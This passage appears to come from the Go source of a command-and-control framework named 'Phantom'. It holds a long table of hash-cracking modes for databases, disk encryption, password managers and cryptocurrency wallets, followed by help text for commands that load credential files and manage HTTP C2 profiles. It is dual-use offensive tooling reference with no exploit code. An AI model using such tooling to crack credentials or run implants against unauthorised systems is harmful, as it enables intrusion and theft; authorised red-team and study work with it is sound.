24600 | SQLCipher                                                  | Database Server
  131 | MSSQL (2000)                                               | Database Server
  132 | MSSQL (2005)                                               | Database Server
 1731 | MSSQL (2012, 2014)                                         | Database Server
24100 | MongoDB ServerKey SCRAM-SHA-1                              | Database Server
24200 | MongoDB ServerKey SCRAM-SHA-256                            | Database Server
   12 | PostgreSQL                                                 | Database Server
11100 | PostgreSQL CRAM (MD5)                                      | Database Server
28600 | PostgreSQL SCRAM-SHA-256                                   | Database Server
 3100 | Oracle H: Type (Oracle 7+)                                 | Database Server
  112 | Oracle S: Type (Oracle 11+)                                | Database Server
12300 | Oracle T: Type (Oracle 12+)                                | Database Server
 7401 | MySQL $A$ (sha256crypt)                                    | Database Server
11200 | MySQL CRAM (SHA1)                                          | Database Server
  200 | MySQL323                                                   | Database Server
  300 | MySQL4.1/MySQL5                                            | Database Server
 8000 | Sybase ASE                                                 | Database Server
 8300 | DNSSEC (NSEC3)                                             | FTP, HTTP, SMTP, LDAP Server
25900 | KNX IP Secure - Device Authentication Code                 | FTP, HTTP, SMTP, LDAP Server
16400 | CRAM-MD5 Dovecot                                           | FTP, HTTP, SMTP, LDAP Server
 1411 | SSHA-256(Base64), LDAP {SSHA256}                           | FTP, HTTP, SMTP, LDAP Server
 1711 | SSHA-512(Base64), LDAP {SSHA512}                           | FTP, HTTP, SMTP, LDAP Server
24900 | Dahua Authentication MD5                                   | FTP, HTTP, SMTP, LDAP Server
10901 | RedHat 389-DS LDAP (PBKDF2-HMAC-SHA256)                    | FTP, HTTP, SMTP, LDAP Server
15000 | FileZilla Server >= 0.9.55                                 | FTP, HTTP, SMTP, LDAP Server
12600 | ColdFusion 10+                                             | FTP, HTTP, SMTP, LDAP Server
 1600 | Apache $apr1$ MD5, md5apr1, MD5 (APR)                      | FTP, HTTP, SMTP, LDAP Server
  141 | Episerver 6.x < .NET 4                                     | FTP, HTTP, SMTP, LDAP Server
 1441 | Episerver 6.x >= .NET 4                                    | FTP, HTTP, SMTP, LDAP Server
 1421 | hMailServer                                                | FTP, HTTP, SMTP, LDAP Server
  101 | nsldap, SHA-1(Base64), Netscape LDAP SHA                   | FTP, HTTP, SMTP, LDAP Server
  111 | nsldaps, SSHA-1(Base64), Netscape LDAP SSHA                | FTP, HTTP, SMTP, LDAP Server
 7700 | SAP CODVN B (BCODE)                                        | Enterprise Application Software (EAS)
 7701 | SAP CODVN B (BCODE) from RFC_READ_TABLE                    | Enterprise Application Software (EAS)
 7800 | SAP CODVN F/G (PASSCODE)                                   | Enterprise Application Software (EAS)
 7801 | SAP CODVN F/G (PASSCODE) from RFC_READ_TABLE               | Enterprise Application Software (EAS)
10300 | SAP CODVN H (PWDSALTEDHASH) iSSHA-1                        | Enterprise Application Software (EAS)
  133 | PeopleSoft                                                 | Enterprise Application Software (EAS)
13500 | PeopleSoft PS_TOKEN                                        | Enterprise Application Software (EAS)
21500 | SolarWinds Orion                                           | Enterprise Application Software (EAS)
21501 | SolarWinds Orion v2                                        | Enterprise Application Software (EAS)
   24 | SolarWinds Serv-U                                          | Enterprise Application Software (EAS)
 8600 | Lotus Notes/Domino 5                                       | Enterprise Application Software (EAS)
 8700 | Lotus Notes/Domino 6                                       | Enterprise Application Software (EAS)
 9100 | Lotus Notes/Domino 8                                       | Enterprise Application Software (EAS)
26200 | OpenEdge Progress Encode                                   | Enterprise Application Software (EAS)
20600 | Oracle Transportation Management (SHA256)                  | Enterprise Application Software (EAS)
 4711 | Huawei sha1(md5($pass).$salt)                              | Enterprise Application Software (EAS)
20711 | AuthMe sha256                                              | Enterprise Application Software (EAS)
22400 | AES Crypt (SHA256)                                         | Full-Disk Encryption (FDE)
27400 | VMware VMX (PBKDF2-HMAC-SHA1 + AES-256-CBC)                | Full-Disk Encryption (FDE)
14600 | LUKS v1 (legacy)                                           | Full-Disk Encryption (FDE)
29541 | LUKS v1 RIPEMD-160 + AES                                   | Full-Disk Encryption (FDE)
29542 | LUKS v1 RIPEMD-160 + Serpent                               | Full-Disk Encryption (FDE)
29543 | LUKS v1 RIPEMD-160 + Twofish                               | Full-Disk Encryption (FDE)
29511 | LUKS v1 SHA-1 + AES                                        | Full-Disk Encryption (FDE)
29512 | LUKS v1 SHA-1 + Serpent                                    | Full-Disk Encryption (FDE)
29513 | LUKS v1 SHA-1 + Twofish                                    | Full-Disk Encryption (FDE)
29521 | LUKS v1 SHA-256 + AES                                      | Full-Disk Encryption (FDE)
29522 | LUKS v1 SHA-256 + Serpent                                  | Full-Disk Encryption (FDE)
29523 | LUKS v1 SHA-256 + Twofish                                  | Full-Disk Encryption (FDE)
29531 | LUKS v1 SHA-512 + AES                                      | Full-Disk Encryption (FDE)
29532 | LUKS v1 SHA-512 + Serpent                                  | Full-Disk Encryption (FDE)
29533 | LUKS v1 SHA-512 + Twofish                                  | Full-Disk Encryption (FDE)
13711 | VeraCrypt RIPEMD160 + XTS 512 bit (legacy)                 | Full-Disk Encryption (FDE)
13712 | VeraCrypt RIPEMD160 + XTS 1024 bit (legacy)                | Full-Disk Encryption (FDE)
13713 | VeraCrypt RIPEMD160 + XTS 1536 bit (legacy)                | Full-Disk Encryption (FDE)
13741 | VeraCrypt RIPEMD160 + XTS 512 bit + boot-mode (legacy)     | Full-Disk Encryption (FDE)
13742 | VeraCrypt RIPEMD160 + XTS 1024 bit + boot-mode (legacy)    | Full-Disk Encryption (FDE)
13743 | VeraCrypt RIPEMD160 + XTS 1536 bit + boot-mode (legacy)    | Full-Disk Encryption (FDE)
29411 | VeraCrypt RIPEMD160 + XTS 512 bit                          | Full-Disk Encryption (FDE)
29412 | VeraCrypt RIPEMD160 + XTS 1024 bit                         | Full-Disk Encryption (FDE)
29413 | VeraCrypt RIPEMD160 + XTS 1536 bit                         | Full-Disk Encryption (FDE)
29441 | VeraCrypt RIPEMD160 + XTS 512 bit + boot-mode              | Full-Disk Encryption (FDE)
29442 | VeraCrypt RIPEMD160 + XTS 1024 bit + boot-mode             | Full-Disk Encryption (FDE)
29443 | VeraCrypt RIPEMD160 + XTS 1536 bit + boot-mode             | Full-Disk Encryption (FDE)
13751 | VeraCrypt SHA256 + XTS 512 bit (legacy)                    | Full-Disk Encryption (FDE)
13752 | VeraCrypt SHA256 + XTS 1024 bit (legacy)                   | Full-Disk Encryption (FDE)
13753 | VeraCrypt SHA256 + XTS 1536 bit (legacy)                   | Full-Disk Encryption (FDE)
13761 | VeraCrypt SHA256 + XTS 512 bit + boot-mode (legacy)        | Full-Disk Encryption (FDE)
13762 | VeraCrypt SHA256 + XTS 1024 bit + boot-mode (legacy)       | Full-Disk Encryption (FDE)
13763 | VeraCrypt SHA256 + XTS 1536 bit + boot-mode (legacy)       | Full-Disk Encryption (FDE)
29451 | VeraCrypt SHA256 + XTS 512 bit                             | Full-Disk Encryption (FDE)
29452 | VeraCrypt SHA256 + XTS 1024 bit                            | Full-Disk Encryption (FDE)
29453 | VeraCrypt SHA256 + XTS 1536 bit                            | Full-Disk Encryption (FDE)
29461 | VeraCrypt SHA256 + XTS 512 bit + boot-mode                 | Full-Disk Encryption (FDE)
29462 | VeraCrypt SHA256 + XTS 1024 bit + boot-mode                | Full-Disk Encryption (FDE)
29463 | VeraCrypt SHA256 + XTS 1536 bit + boot-mode                | Full-Disk Encryption (FDE)
13721 | VeraCrypt SHA512 + XTS 512 bit (legacy)                    | Full-Disk Encryption (FDE)
13722 | VeraCrypt SHA512 + XTS 1024 bit (legacy)                   | Full-Disk Encryption (FDE)
13723 | VeraCrypt SHA512 + XTS 1536 bit (legacy)                   | Full-Disk Encryption (FDE)
29421 | VeraCrypt SHA512 + XTS 512 bit                             | Full-Disk Encryption (FDE)
29422 | VeraCrypt SHA512 + XTS 1024 bit                            | Full-Disk Encryption (FDE)
29423 | VeraCrypt SHA512 + XTS 1536 bit                            | Full-Disk Encryption (FDE)
13771 | VeraCrypt Streebog-512 + XTS 512 bit (legacy)              | Full-Disk Encryption (FDE)
13772 | VeraCrypt Streebog-512 + XTS 1024 bit (legacy)             | Full-Disk Encryption (FDE)
13773 | VeraCrypt Streebog-512 + XTS 1536 bit (legacy)             | Full-Disk Encryption (FDE)
13781 | VeraCrypt Streebog-512 + XTS 512 bit + boot-mode (legacy)  | Full-Disk Encryption (FDE)
13782 | VeraCrypt Streebog-512 + XTS 1024 bit + boot-mode (legacy) | Full-Disk Encryption (FDE)
13783 | VeraCrypt Streebog-512 + XTS 1536 bit + boot-mode (legacy) | Full-Disk Encryption (FDE)
29471 | VeraCrypt Streebog-512 + XTS 512 bit                       | Full-Disk Encryption (FDE)
29472 | VeraCrypt Streebog-512 + XTS 1024 bit                      | Full-Disk Encryption (FDE)
29473 | VeraCrypt Streebog-512 + XTS 1536 bit                      | Full-Disk Encryption (FDE)
29481 | VeraCrypt Streebog-512 + XTS 512 bit + boot-mode           | Full-Disk Encryption (FDE)
29482 | VeraCrypt Streebog-512 + XTS 1024 bit + boot-mode          | Full-Disk Encryption (FDE)
29483 | VeraCrypt Streebog-512 + XTS 1536 bit + boot-mode          | Full-Disk Encryption (FDE)
13731 | VeraCrypt Whirlpool + XTS 512 bit (legacy)                 | Full-Disk Encryption (FDE)
13732 | VeraCrypt Whirlpool + XTS 1024 bit (legacy)                | Full-Disk Encryption (FDE)
13733 | VeraCrypt Whirlpool + XTS 1536 bit (legacy)                | Full-Disk Encryption (FDE)
29431 | VeraCrypt Whirlpool + XTS 512 bit                          | Full-Disk Encryption (FDE)
29432 | VeraCrypt Whirlpool + XTS 1024 bit                         | Full-Disk Encryption (FDE)
29433 | VeraCrypt Whirlpool + XTS 1536 bit                         | Full-Disk Encryption (FDE)
23900 | BestCrypt v3 Volume Encryption                             | Full-Disk Encryption (FDE)
16700 | FileVault 2                                                | Full-Disk Encryption (FDE)
27500 | VirtualBox (PBKDF2-HMAC-SHA256 & AES-128-XTS)              | Full-Disk Encryption (FDE)
27600 | VirtualBox (PBKDF2-HMAC-SHA256 & AES-256-XTS)              | Full-Disk Encryption (FDE)
20011 | DiskCryptor SHA512 + XTS 512 bit                           | Full-Disk Encryption (FDE)
20012 | DiskCryptor SHA512 + XTS 1024 bit                          | Full-Disk Encryption (FDE)
20013 | DiskCryptor SHA512 + XTS 1536 bit                          | Full-Disk Encryption (FDE)
22100 | BitLocker                                                  | Full-Disk Encryption (FDE)
12900 | Android FDE (Samsung DEK)                                  | Full-Disk Encryption (FDE)
 8800 | Android FDE <= 4.3                                         | Full-Disk Encryption (FDE)
18300 | Apple File System (APFS)                                   | Full-Disk Encryption (FDE)
 6211 | TrueCrypt RIPEMD160 + XTS 512 bit (legacy)                 | Full-Disk Encryption (FDE)
 6212 | TrueCrypt RIPEMD160 + XTS 1024 bit (legacy)                | Full-Disk Encryption (FDE)
 6213 | TrueCrypt RIPEMD160 + XTS 1536 bit (legacy)                | Full-Disk Encryption (FDE)
 6241 | TrueCrypt RIPEMD160 + XTS 512 bit + boot-mode (legacy)     | Full-Disk Encryption (FDE)
 6242 | TrueCrypt RIPEMD160 + XTS 1024 bit + boot-mode (legacy)    | Full-Disk Encryption (FDE)
 6243 | TrueCrypt RIPEMD160 + XTS 1536 bit + boot-mode (legacy)    | Full-Disk Encryption (FDE)
29311 | TrueCrypt RIPEMD160 + XTS 512 bit                          | Full-Disk Encryption (FDE)
29312 | TrueCrypt RIPEMD160 + XTS 1024 bit                         | Full-Disk Encryption (FDE)
29313 | TrueCrypt RIPEMD160 + XTS 1536 bit                         | Full-Disk Encryption (FDE)
29341 | TrueCrypt RIPEMD160 + XTS 512 bit + boot-mode              | Full-Disk Encryption (FDE)
29342 | TrueCrypt RIPEMD160 + XTS 1024 bit + boot-mode             | Full-Disk Encryption (FDE)
29343 | TrueCrypt RIPEMD160 + XTS 1536 bit + boot-mode             | Full-Disk Encryption (FDE)
 6221 | TrueCrypt SHA512 + XTS 512 bit (legacy)                    | Full-Disk Encryption (FDE)
 6222 | TrueCrypt SHA512 + XTS 1024 bit (legacy)                   | Full-Disk Encryption (FDE)
 6223 | TrueCrypt SHA512 + XTS 1536 bit (legacy)                   | Full-Disk Encryption (FDE)
29321 | TrueCrypt SHA512 + XTS 512 bit                             | Full-Disk Encryption (FDE)
29322 | TrueCrypt SHA512 + XTS 1024 bit                            | Full-Disk Encryption (FDE)
29323 | TrueCrypt SHA512 + XTS 1536 bit                            | Full-Disk Encryption (FDE)
 6231 | TrueCrypt Whirlpool + XTS 512 bit (legacy)                 | Full-Disk Encryption (FDE)
 6232 | TrueCrypt Whirlpool + XTS 1024 bit (legacy)                | Full-Disk Encryption (FDE)
 6233 | TrueCrypt Whirlpool + XTS 1536 bit (legacy)                | Full-Disk Encryption (FDE)
29331 | TrueCrypt Whirlpool + XTS 512 bit                          | Full-Disk Encryption (FDE)
29332 | TrueCrypt Whirlpool + XTS 1024 bit                         | Full-Disk Encryption (FDE)
29333 | TrueCrypt Whirlpool + XTS 1536 bit                         | Full-Disk Encryption (FDE)
12200 | eCryptfs                                                   | Full-Disk Encryption (FDE)
10400 | PDF 1.1 - 1.3 (Acrobat 2 - 4)                              | Document
10410 | PDF 1.1 - 1.3 (Acrobat 2 - 4), collider #1                 | Document
10420 | PDF 1.1 - 1.3 (Acrobat 2 - 4), collider #2                 | Document
10500 | PDF 1.4 - 1.6 (Acrobat 5 - 8)                              | Document
25400 | PDF 1.4 - 1.6 (Acrobat 5 - 8) - user and owner pass        | Document
10600 | PDF 1.7 Level 3 (Acrobat 9)                                | Document
10700 | PDF 1.7 Level 8 (Acrobat 10 - 11)                          | Document
 9400 | MS Office 2007                                             | Document
 9500 | MS Office 2010                                             | Document
 9600 | MS Office 2013                                             | Document
25300 | MS Office 2016 - SheetProtection                           | Document
 9700 | MS Office <= 2003 $0/$1, MD5 + RC4                         | Document
 9710 | MS Office <= 2003 $0/$1, MD5 + RC4, collider #1            | Document
 9720 | MS Office <= 2003 $0/$1, MD5 + RC4, collider #2            | Document
 9810 | MS Office <= 2003 $3, SHA1 + RC4, collider #1              | Document
 9820 | MS Office <= 2003 $3, SHA1 + RC4, collider #2              | Document
 9800 | MS Office <= 2003 $3/$4, SHA1 + RC4                        | Document
18400 | Open Document Format (ODF) 1.2 (SHA-256, AES)              | Document
18600 | Open Document Format (ODF) 1.1 (SHA-1, Blowfish)           | Document
16200 | Apple Secure Notes                                         | Document
23300 | Apple iWork                                                | Document
 6600 | 1Password, agilekeychain                                   | Password Manager
 8200 | 1Password, cloudkeychain                                   | Password Manager
 9000 | Password Safe v2                                           | Password Manager
 5200 | Password Safe v3                                           | Password Manager
 6800 | LastPass + LastPass sniffed                                | Password Manager
13400 | KeePass 1 (AES/Twofish) and KeePass 2 (AES)                | Password Manager
29700 | KeePass 1 (AES/Twofish) and KeePass 2 (AES) - keyfile only | Password Manager
23400 | Bitwarden                                                  | Password Manager
16900 | Ansible Vault                                              | Password Manager
26000 | Mozilla key3.db                                            | Password Manager
26100 | Mozilla key4.db                                            | Password Manager
23100 | Apple Keychain                                             | Password Manager
11600 | 7-Zip                                                      | Archive
12500 | RAR3-hp                                                    | Archive
23700 | RAR3-p (Uncompressed)                                      | Archive
13000 | RAR5                                                       | Archive
17220 | PKZIP (Compressed Multi-File)                              | Archive
17200 | PKZIP (Compressed)                                         | Archive
17225 | PKZIP (Mixed Multi-File)                                   | Archive
17230 | PKZIP (Mixed Multi-File Checksum-Only)                     | Archive
17210 | PKZIP (Uncompressed)                                       | Archive
20500 | PKZIP Master Key                                           | Archive
20510 | PKZIP Master Key (6 byte optimization)                     | Archive
23001 | SecureZIP AES-128                                          | Archive
23002 | SecureZIP AES-192                                          | Archive
23003 | SecureZIP AES-256                                          | Archive
13600 | WinZip                                                     | Archive
18900 | Android Backup                                             | Archive
24700 | Stuffit5                                                   | Archive
13200 | AxCrypt 1                                                  | Archive
13300 | AxCrypt 1 in-memory SHA1                                   | Archive
23500 | AxCrypt 2 AES-128                                          | Archive
23600 | AxCrypt 2 AES-256                                          | Archive
14700 | iTunes backup < 10.0                                       | Archive
14800 | iTunes backup >= 10.0                                      | Archive
 8400 | WBB3 (Woltlab Burning Board)                               | Forums, CMS, E-Commerce
 2612 | PHPS                                                       | Forums, CMS, E-Commerce
  121 | SMF (Simple Machines Forum) > v1.1                         | Forums, CMS, E-Commerce
 3711 | MediaWiki B type                                           | Forums, CMS, E-Commerce
 4521 | Redmine                                                    | Forums, CMS, E-Commerce
24800 | Umbraco HMAC-SHA1                                          | Forums, CMS, E-Commerce
   11 | Joomla < 2.5.18                                            | Forums, CMS, E-Commerce
13900 | OpenCart                                                   | Forums, CMS, E-Commerce
11000 | PrestaShop                                                 | Forums, CMS, E-Commerce
16000 | Tripcode                                                   | Forums, CMS, E-Commerce
 7900 | Drupal7                                                    | Forums, CMS, E-Commerce
 4522 | PunBB                                                      | Forums, CMS, E-Commerce
 2811 | MyBB 1.2+, IPB2+ (Invision Power Board)                    | Forums, CMS, E-Commerce
 2611 | vBulletin < v3.8.5                                         | Forums, CMS, E-Commerce
 2711 | vBulletin >= v3.8.5                                        | Forums, CMS, E-Commerce
25600 | bcrypt(md5($pass)) / bcryptmd5                             | Forums, CMS, E-Commerce
25800 | bcrypt(sha1($pass)) / bcryptsha1                           | Forums, CMS, E-Commerce
28400 | bcrypt(sha512($pass)) / bcryptsha512                       | Forums, CMS, E-Commerce
   21 | osCommerce, xt:Commerce                                    | Forums, CMS, E-Commerce
18100 | TOTP (HMAC-SHA1)                                           | One-Time Password
 2000 | STDOUT                                                     | Plaintext
99999 | Plaintext                                                  | Plaintext
21600 | Web2py pbkdf2-sha512                                       | Framework
10000 | Django (PBKDF2-SHA256)                                     | Framework
  124 | Django (SHA-1)                                             | Framework
12001 | Atlassian (PBKDF2-HMAC-SHA1)                               | Framework
19500 | Ruby on Rails Restful-Authentication                       | Framework
27200 | Ruby on Rails Restful Auth (one round, no sitekey)         | Framework
30000 | Python Werkzeug MD5 (HMAC-MD5 (key = $salt))               | Framework
30120 | Python Werkzeug SHA256 (HMAC-SHA256 (key = $salt))         | Framework
20200 | Python passlib pbkdf2-sha512                               | Framework
20300 | Python passlib pbkdf2-sha256                               | Framework
20400 | Python passlib pbkdf2-sha1                                 | Framework
24410 | PKCS#8 Private Keys (PBKDF2-HMAC-SHA1 + 3DES/AES)          | Private Key
24420 | PKCS#8 Private Keys (PBKDF2-HMAC-SHA256 + 3DES/AES)        | Private Key
15500 | JKS Java Key Store Private Keys (SHA1)                     | Private Key
22911 | RSA/DSA/EC/OpenSSH Private Keys ($0$)                      | Private Key
22921 | RSA/DSA/EC/OpenSSH Private Keys ($6$)                      | Private Key
22931 | RSA/DSA/EC/OpenSSH Private Keys ($1, $3$)                  | Private Key
22941 | RSA/DSA/EC/OpenSSH Private Keys ($4$)                      | Private Key
22951 | RSA/DSA/EC/OpenSSH Private Keys ($5$)                      | Private Key
23200 | XMPP SCRAM PBKDF2-SHA1                                     | Instant Messaging Service
28300 | Teamspeak 3 (channel hash)                                 | Instant Messaging Service
22600 | Telegram Desktop < v2.1.14 (PBKDF2-HMAC-SHA1)              | Instant Messaging Service
24500 | Telegram Desktop >= v2.1.14 (PBKDF2-HMAC-SHA512)           | Instant Messaging Service
22301 | Telegram Mobile App Passcode (SHA256)                      | Instant Messaging Service
   23 | Skype                                                      | Instant Messaging Service
29600 | Terra Station Wallet (AES256-CBC(PBKDF2($pass)))           | Cryptocurrency Wallet
26600 | MetaMask Wallet                                            | Cryptocurrency Wallet
21000 | BitShares v0.x - sha512(sha512_bin(pass))                  | Cryptocurrency Wallet
28501 | Bitcoin WIF private key (P2PKH), compressed                | Cryptocurrency Wallet
28502 | Bitcoin WIF private key (P2PKH), uncompressed              | Cryptocurrency Wallet
28503 | Bitcoin WIF private key (P2WPKH, Bech32), compressed       | Cryptocurrency Wallet
28504 | Bitcoin WIF private key (P2WPKH, Bech32), uncompressed     | Cryptocurrency Wallet
28505 | Bitcoin WIF private key (P2SH(P2WPKH)), compressed         | Cryptocurrency Wallet
28506 | Bitcoin WIF private key (P2SH(P2WPKH)), uncompressed       | Cryptocurrency Wallet
11300 | Bitcoin/Litecoin wallet.dat                                | Cryptocurrency Wallet
16600 | Electrum Wallet (Salt-Type 1-3)                            | Cryptocurrency Wallet
21700 | Electrum Wallet (Salt-Type 4)                              | Cryptocurrency Wallet
21800 | Electrum Wallet (Salt-Type 5)                              | Cryptocurrency Wallet
12700 | Blockchain, My Wallet                                      | Cryptocurrency Wallet
15200 | Blockchain, My Wallet, V2                                  | Cryptocurrency Wallet
18800 | Blockchain, My Wallet, Second Password (SHA256)            | Cryptocurrency Wallet
25500 | Stargazer Stellar Wallet XLM                               | Cryptocurrency Wallet
16300 | Ethereum Pre-Sale Wallet, PBKDF2-HMAC-SHA256               | Cryptocurrency Wallet
15600 | Ethereum Wallet, PBKDF2-HMAC-SHA256                        | Cryptocurrency Wallet
15700 | Ethereum Wallet, SCRYPT                                    | Cryptocurrency Wallet
22500 | MultiBit Classic .key (MD5)                                | Cryptocurrency Wallet
27700 | MultiBit Classic .wallet (scrypt)                          | Cryptocurrency Wallet
22700 | MultiBit HD (scrypt)                                       | Cryptocurrency Wallet
28200 | Exodus Desktop Wallet (scrypt)                             | Cryptocurrency Wallet
`

	hashNewlineFormat          = "hash"
	userColonHashNewlineFormat = "user:hash"
	csvFormat                  = "csv"
	credsAddFileHelp           = fmt.Sprintf(`[[.Bold]]Command:[[.Normal]] creds add file
[[.Bold]]About:[[.Normal]] Add a file containing credentials to the database.

[[.Bold]]File Formats:[[.Normal]]
% 10s - One hash per line.
% 10s - A file containing lines of 'username:hash' pairs.
% 10s - A CSV file containing 'username,hash' pairs (additional columns ignored).
`, hashNewlineFormat, userColonHashNewlineFormat, csvFormat)

	c2ProfilesHelp = `[[.Bold]]Command:[[.Normal]] c2profile
[[.Bold]]About:[[.Normal]] Display details of HTTP C2 profiles loaded into Phantom.
`

	C2ProfileImportStr = `[[.Bold]]Command:[[.Normal]] Import
	[[.Bold]]About:[[.Normal]] Load custom HTTP C2 profiles.
	`
	c2GenerateHelp = `[[.Bold]]Command:[[.Normal]] C2 Profile generate
[[.Bold]]About:[[.Normal]] Generate C2 profile using a file containing urls.
Optionaly import profile or use another profile as a base template for the new profile.
	`

	grepHelp = `[[.Bold]]Command:[[.Normal]] grep [flags / options] <search pattern> <path>
[[.Bold]]About:[[.Normal]] Search a file or path for a search pattern
[[.Bold]][[.Underline]]Search Patterns[[.Normal]]
Search patterns use RE2 regular expression syntax.
[[.Bold]][[.Underline]]Binary Files[[.Normal]]
When searching a binary file, grep will only return the line that matches if it exclusively contains UTF-8 printable characters.
Before, after, and context options are disabled for binary files.
[[.Bold]][[.Underline]]Path Filters[[.Normal]]
Filters are a way to limit searches to file names matching given criteria. Filters DO NOT apply to directory names.

Filters are specified after the path.  A blank path will filter on names in the current directory.  For example:
grep something /etc
